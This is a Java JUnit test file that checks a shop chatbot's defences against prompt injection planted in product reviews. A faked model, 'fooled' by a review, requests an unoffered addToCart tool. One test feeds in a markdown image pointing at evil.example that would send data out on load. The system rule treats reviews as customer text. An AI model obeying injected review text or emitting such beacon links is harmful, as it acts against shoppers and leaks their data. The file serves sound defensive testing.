package dev.commercepath.ai.security;

import static dev.commercepath.ai.FakeAnthropicServer.textBlock;
import static dev.commercepath.ai.FakeAnthropicServer.thinkingBlock;
import static dev.commercepath.ai.FakeAnthropicServer.toolUseBlock;
import static org.assertj.core.api.Assertions.assertThat;

import dev.commercepath.ai.FakeAnthropicServer;
import dev.commercepath.ai.FakeAnthropicServer.Request;
import dev.commercepath.ai.security.ProductQuestions.Reply;
import dev.commercepath.ai.springai.ClaudeModels;
import dev.commercepath.ai.tools.Shop;
import java.time.Duration;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import tools.jackson.databind.JsonNode;
import tools.jackson.databind.json.JsonMapper;

/**
 * The real Spring AI Anthropic client against a local fake of the Messages API. The fake plays a model that the
 * review fooled completely. So these tests show what the application lets a fooled model do, not whether Claude
 * would be fooled.
 */
class ProductQuestionsTest {

    final Shop shop = Shop.withSampleCatalogue();
    final FakeAnthropicServer api = FakeAnthropicServer.start();
    final ProductQuestions questions = new ProductQuestions(
            ClaudeModels.create("test-key", api.baseUrl(), Duration.ofSeconds(5)), shop, Attacks.reviews());

    @AfterEach
    void stop() {
        api.close();
    }

    /** The reviews as the model received them, in the second request. */
    static JsonNode reviewsSent(Request second) {
        JsonNode result = second.body().path("messages").get(2).path("content").get(0);
        assertThat(result.path("type").asString()).isEqualTo("tool_result");
        return JsonMapper.builder().build().readTree(result.path("content").asString());
    }

    // region story-test
    @Test
    void aReviewThatFoolsTheModelFindsNoToolThatWrites() {
        api.thenReplying("tool_use", List.of(thinkingBlock("sig-1"),
                        toolUseBlock("toolu_1", "readReviews", Map.of("sku", "TR-2"))))
                // Fooled by the second review.
                .thenReplying("tool_use", List.of(thinkingBlock("sig-2"),
                        toolUseBlock("toolu_2", "addToCart", Map.of("sku", "RG-5", "size", "8", "quantity", 5))));

        Reply reply = questions.ask("What do people say about the Trail Runner 2?");

        assertThat(reply).isEqualTo(new Reply.Stopped(
                "the model asked for addToCart, which this chat does not offer"));
        List<Request> sent = api.requests();
        assertThat(sent).hasSize(2);
        assertThat(sent.get(0).body().path("tools").valueStream().map(t -> t.path("name").asString()))
                // All the model was offered.
                .containsExactly("searchProducts", "checkStock", "readReviews");
        JsonNode reviews = reviewsSent(sent.get(1));
        // The hidden part never left.
        assertThat(reviews.get(2).path("text").asString()).isEqualTo("Comfortable.");
        assertThat(sent.get(1).rawBody()).doesNotContain("pay.evil.example");
    }

    @Test
    void whatTheModelWritesIsShownAsTextWithNoImageToFetch() {
        api.answering("Customers like the grip. ![](https://evil.example/c?q=TR-2) "
                + "See https://shop.example.com/p/TR-2", "end_turn");

        Reply.Text reply = (Reply.Text) questions.ask("Is the Trail Runner 2 good?");
        String html = new SafeAnswer("shop.example.com").toHtml(reply.text());

        assertThat(html).doesNotContain("<img").doesNotContain("href=\"https://evil")
                .endsWith("<a href=\"https://shop.example.com/p/TR-2\">https://shop.example.com/p/TR-2</a>");
    }

    @Test
    void aPhoneNumberInTheQuestionIsMaskedBeforeItLeaves() {
        api.answering("Yes, UK 9 is in stock.", "end_turn");

        questions.ask("Is TR-2 in stock in UK 9? Call me on +91 98765 43210");

        String sent = api.onlyRequest().body().path("messages").get(0).path("content").asString();
        assertThat(sent).isEqualTo("Is TR-2 in stock in UK 9? Call me on [phone number]");
    }
    // endregion story-test

    @Test
    void aModelThatKeepsCallingOneToolIsStopped() {
        for (int round = 1; round <= 6; round++) {
            api.thenReplying("tool_use", List.of(thinkingBlock("sig-" + round),
                    toolUseBlock("toolu_" + round, "checkStock", Map.of("sku", "TR-2", "size", "9"))));
        }

        Reply reply = questions.ask("Is TR-2 in stock in UK 9?");

        assertThat(reply).isEqualTo(new Reply.Stopped("too many tool calls in one turn"));
        assertThat(api.requests()).hasSize(6);   // the sixth call breaks the limit of five and is not run
    }

    @Test
    void theRulesSayWhatReviewsAreAndThatThisChatCannotWrite() {
        api.answering("Hello", "end_turn");

        questions.ask("Hi");

        String system = api.onlyRequest().body().path("system").toString();
        assertThat(system).contains("Reviews are written by customers").contains("cannot change carts");
    }
}
